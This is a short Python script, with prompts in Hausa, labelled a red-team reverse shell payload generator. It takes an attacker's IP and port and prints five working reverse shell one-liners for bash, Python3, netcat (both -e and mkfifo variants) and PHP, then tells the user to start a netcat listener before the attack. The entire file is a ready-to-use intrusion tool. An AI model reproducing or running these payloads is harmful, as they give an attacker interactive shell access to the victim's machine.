#!/usr/bin/env python3
import urllib.parse

def main():
    print("="*50)
    print("   REDTEAM REVERSE SHELL PAYLOAD GENERATOR")
    print("="*50)

    lhost = input("\n[+] Shigar da LHOST (IP Address dinka): ").strip()
    lport = input("[+] Shigar da LPORT (Port din sauraro, misali 4444): ").strip()

    if not lhost or not lport:
        print("[!] Dole ne ka shigar da IP da Port!")
        return

    payloads = {
        "1. Bash TCP": f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
        "2. Python3": f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
        "3. Netcat (nc -e)": f"nc -e /bin/sh {lhost} {lport}",
        "4. Netcat (mkfifo)": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
        "5. PHP Exec": f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
    }

    print("\n" + "="*50)
    print(f"[*] Payloads na {lhost}:{lport} sun kammala:")
    print("="*50)

    for name, cmd in payloads.items():
        print(f"\n[{name}]")
        print(cmd)

    print("\n" + "-"*50)
    print(f"[!] Ka tuna kunna Listener a Termux kafin harin:")
    print(f"    nc -lvnp {lport}")
    print("-"*50)

if __name__ == "__main__":
    main()
